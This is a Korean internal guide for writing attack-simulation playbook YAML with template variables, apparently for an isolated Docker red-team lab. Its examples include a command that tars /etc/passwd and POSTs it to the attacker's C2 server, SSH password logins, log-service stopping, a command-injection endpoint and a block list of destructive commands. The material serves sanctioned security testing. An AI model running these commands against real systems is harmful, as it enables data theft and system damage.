# Playbook 템플릿 변수 가이드

> **대상**: Core Service 팀 (Scenario Generator → Playbook YAML 생성)
> **작성일**: 2026-02-23
> **작성자**: 최동진 (Execution Service 담당)

## 왜 필요한가

Execution Service는 Docker 격리 환경에서 Playbook을 실행합니다.
이 환경의 IP, 호스트명, 인증 정보 등은 **고정된 내부 값**이므로, Playbook에 임의의 IP(`192.168.1.100`)나 호스트명(`target.example.com`)을 하드코딩하면 **명령이 실패**합니다.

**템플릿 변수**를 사용하면 Execution Service가 실행 시점에 올바른 값으로 자동 치환합니다.

---

## 문법

```
{{변수명}}
```

- 이중 중괄호로 감싼다: `{{`, `}}`
- 변수명은 **대문자 + 숫자 + 언더스코어**만 허용: `[A-Z][A-Z0-9_]*`
- 공백 불가: `{{ VICTIM_IP }}` ← 이렇게 쓰면 안 됨

---

## 사용 가능한 변수

### 네트워크

| 변수 | 기본값 | 설명 |
|------|--------|------|
| `{{ATTACKER_IP}}` | `10.10.0.2` | 공격자 컨테이너 IP |
| `{{VICTIM_IP}}` | `10.10.0.3` | 피해자 컨테이너 IP |
| `{{ATTACKER_HOST}}` | `attacker` | 공격자 호스트명 |
| `{{VICTIM_HOST}}` | `victim` | 피해자 호스트명 |
| `{{SUBNET}}` | `10.10.0.0/24` | 내부 네트워크 서브넷 |
| `{{GATEWAY}}` | `10.10.0.1` | 게이트웨이 IP |

### 서비스 포트

| 변수 | 기본값 | 설명 |
|------|--------|------|
| `{{SSH_PORT}}` | `22` | SSH 서비스 포트 |
| `{{HTTP_PORT}}` | `80` | Apache HTTP 포트 |
| `{{FTP_PORT}}` | `21` | FTP 서비스 포트 |
| `{{ATTACKER_HTTP_PORT}}` | `8080` | 공격자 C2 수신 서버 포트 |

### 인증 정보

| 변수 | 기본값 | 설명 |
|------|--------|------|
| `{{VICTIM_USER}}` | `victim` | 피해자 일반 계정 |
| `{{VICTIM_PASSWORD}}` | `password123` | 피해자 계정 비밀번호 |
| `{{ROOT_PASSWORD}}` | `toor` | root 비밀번호 |

### 경로

| 변수 | 기본값 | 설명 |
|------|--------|------|
| `{{LOOT_DIR}}` | `/tmp/loot` | 수집 데이터 저장 경로 |

---

## Playbook YAML 작성 예시

### 올바른 예시

```yaml
scenario: 리눅스 웹 서버 침투
tests:
  - technique: T1046
    command: "nmap -sT -p {{SSH_PORT}},{{HTTP_PORT}} {{VICTIM_IP}}"
    executor: bash
    target: attacker
    execution_mode: docker

  - technique: T1110
    command: "sshpass -p '{{VICTIM_PASSWORD}}' ssh -o StrictHostKeyChecking=no {{VICTIM_USER}}@{{VICTIM_IP}} 'whoami'"
    executor: bash
    target: attacker
    execution_mode: docker

  - technique: T1005
    command: "cat /home/{{VICTIM_USER}}/confidential/secrets.txt"
    executor: bash
    target: victim
    execution_mode: docker

  - technique: T1041
    command: "tar czf {{LOOT_DIR}}/exfil.tar.gz /etc/passwd && curl -X POST http://{{ATTACKER_IP}}:8080/upload -F 'file=@{{LOOT_DIR}}/exfil.tar.gz'"
    executor: bash
    target: victim
    execution_mode: docker
```

### 잘못된 예시

```yaml
# BAD: IP 하드코딩
command: "nmap 192.168.1.100"

# BAD: 존재하지 않는 호스트명
command: "ssh victim@target-server"

# BAD: 외부 URL (내부 네트워크이므로 접근 불가)
command: "curl https://raw.githubusercontent.com/..."

# BAD: 소문자 변수명 (인식 안 됨)
command: "nmap {{victim_ip}}"

# BAD: 공백 포함 (인식 안 됨)
command: "nmap {{ VICTIM_IP }}"
```

---

## 출력 검증 (expected_output)

각 스텝에 `expected_output` 필드를 추가하면, 실행 결과의 stdout에서 해당 패턴을 검색하여 **실제로 공격이 성공했는지** 검증합니다. 패턴은 Python 정규식(regex)입니다.

```yaml
- technique: T1046
  command: "nmap -sT -p 22,80 {{VICTIM_IP}}"
  expected_output: "open"           # 열린 포트가 있어야 성공
  target: attacker

- technique: T1110
  command: "sshpass -p '{{VICTIM_PASSWORD}}' ssh -o StrictHostKeyChecking=no {{VICTIM_USER}}@{{VICTIM_IP}} 'whoami'"
  expected_output: "victim"         # whoami 결과가 "victim"이어야 성공
  target: attacker

- technique: T1082
  command: "uname -a"
  expected_output: "Linux"          # Linux 커널 정보가 포함되어야 성공
  target: attacker
```

- exit code가 0이어도 `expected_output` 패턴이 매칭되지 않으면 **FAILED** 처리됩니다.
- `expected_output`은 선택 사항입니다. 생략하면 exit code만으로 판단합니다.
- 대소문자를 구분합니다. 대소문자 무시가 필요하면 `(?i)` 플래그를 사용하세요.

---

## 명령어 작성 규칙 (필수)

### 실패를 숨기지 마라

명령이 실패하면 exit code가 0이 아닌 값을 반환해야 합니다. 다음 패턴은 **금지**합니다:

```yaml
# BAD: || echo로 실패를 감춤 — 항상 exit 0
command: "curl http://{{ATTACKER_IP}}:8080/upload -F 'file=@/tmp/data' || echo 'done'"

# BAD: ; echo로 실패를 감춤
command: "systemctl stop rsyslog ; echo 'stopped'"

# BAD: 2>/dev/null로 에러를 숨기고 빈 출력으로 성공 처리
command: "find /nonexistent 2>/dev/null"
```

올바른 작성법:

```yaml
# GOOD: 실패하면 실패로 보고됨
command: "curl -f http://{{ATTACKER_IP}}:{{ATTACKER_HTTP_PORT}}/upload -F 'file=@/tmp/data'"

# GOOD: service 명령 사용, 실패하면 FAILED
command: "service rsyslog stop"

# GOOD: 에러 메시지는 보존하되 exit code는 정직하게
command: "find /home -name 'credentials' -type f"
```

### 멱등성을 확보하라

Playbook은 여러 번 실행될 수 있습니다. 반복 실행에도 동일한 결과가 나와야 합니다:

```yaml
# BAD: 두 번째 실행부터 실패 (이미 유저 존재)
command: "useradd evil_user"

# GOOD: 이미 존재하면 건너뜀
command: "id evil_user 2>/dev/null || useradd -M -N -r -s /bin/bash evil_user"

# BAD: 파일이 이미 있으면 에러
command: "mkdir /tmp/loot"

# GOOD: 이미 있어도 정상
command: "mkdir -p {{LOOT_DIR}}"
```

---

## Playbook 레벨 변수 오버라이드

기본값과 다른 환경에서 실행할 때, YAML에 `variables` 섹션을 추가할 수 있습니다:

```yaml
scenario: 커스텀 환경 테스트
variables:
  VICTIM_IP: "172.16.0.10"
  VICTIM_USER: "admin"
  VICTIM_PASSWORD: "admin123"
tests:
  - technique: T1110
    command: "sshpass -p '{{VICTIM_PASSWORD}}' ssh {{VICTIM_USER}}@{{VICTIM_IP}} 'id'"
    executor: bash
    target: attacker
    execution_mode: docker
```

`variables`는 선택 사항이며, 생략하면 기본값이 사용됩니다.

---

## Docker 환경 제약사항

Playbook 명령어 작성 시 반드시 고려해야 할 사항:

### 사용 가능한 도구

**attacker 컨테이너** (target: attacker)
- nmap, hydra, nikto, sqlmap
- curl, wget, sshpass, ssh
- python3, scapy, paramiko, impacket
- tcpdump, netcat, rsync, zip
- **C2 수신 서버**: `http://{{ATTACKER_IP}}:{{ATTACKER_HTTP_PORT}}/` (POST 파일 수신 → `/tmp/loot/received/`에 저장)

**victim 컨테이너** (target: victim)
- openssh-server, apache2, vsftpd
- python3, sudo, cron, rsyslog
- curl, zip, rsync, tar, net-tools, procps
- **취약 웹 엔드포인트**:
  - `http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=<명령>` — 명령 인젝션 (T1190)
  - `curl -X POST http://{{VICTIM_IP}}/cgi-bin/upload.sh -F 'file=@path'` — 파일 업로드 (T1105)

### 사용 불가능한 것

| 제한 | 이유 |
|------|------|
| `systemctl` | 컨테이너에 systemd 없음. `service` 명령 사용 |
| 외부 인터넷 접근 | `internal: true` 네트워크 — 외부 URL, DNS 해석 불가 |
| 커널 모듈 (`insmod`, `modprobe`) | Docker에서 불가, VM 전용 |
| `apt-get install` | 런타임 패키지 설치 불가 (네트워크 차단) |

### Safety Guard 차단 명령

아래 명령은 Safety Guard에 의해 **자동 차단**됩니다:
- `rm -rf /` (루트 삭제)
- `mkfs`, `dd of=/dev/sda` (디스크 파괴)
- `:(){ :|:& };:` (fork bomb)
- `chmod -R 777 /` (전체 권한 변경)
- `tee`로 시스템 파일 쓰기

차단된 스텝은 `BLOCKED` 상태로 기록되며, 나머지 스텝은 계속 실행됩니다.

---

## LLM 프롬프트에 포함할 내용 (제안)

시나리오 생성 LLM의 시스템 프롬프트에 아래 내용을 추가하면 올바른 Playbook이 생성됩니다:

```
명령어에서 IP, 호스트명, 인증 정보는 반드시 템플릿 변수를 사용하라:
- 피해자 IP: {{VICTIM_IP}}, 호스트: {{VICTIM_HOST}}
- 공격자 IP: {{ATTACKER_IP}}, 호스트: {{ATTACKER_HOST}}
- SSH 계정: {{VICTIM_USER}} / {{VICTIM_PASSWORD}}
- root 비밀번호: {{ROOT_PASSWORD}}
- 수집 경로: {{LOOT_DIR}}
- 서비스 포트: SSH={{SSH_PORT}}, HTTP={{HTTP_PORT}}, FTP={{FTP_PORT}}

IP나 호스트명을 절대 하드코딩하지 마라.
외부 인터넷 URL을 사용하지 마라 (격리 네트워크).
systemctl 대신 service 명령을 사용하라.
공격자 C2 수신 서버: http://{{ATTACKER_IP}}:{{ATTACKER_HTTP_PORT}}/
피해자 취약 웹: http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=<명령>

|| echo, ; echo 패턴으로 실패를 숨기지 마라. 실패하면 FAILED로 보고해야 한다.
expected_output 필드로 출력 검증 패턴을 명시하라 (정규식).
반복 실행에 대비하여 멱등한 명령어를 작성하라.
```

---

## 요약

1. IP/호스트명/인증 정보 → `{{변수명}}` 사용
2. 대문자 + 언더스코어 (공백 없음)
3. 외부 URL 사용 금지
4. `systemctl` 대신 `service` 사용
5. `variables` 섹션은 선택 사항 (기본값으로 충분)
6. `|| echo`, `; echo`로 실패를 숨기지 말 것
7. `expected_output`으로 출력 검증 패턴 명시
8. 멱등한 명령어 작성 (반복 실행 대비)
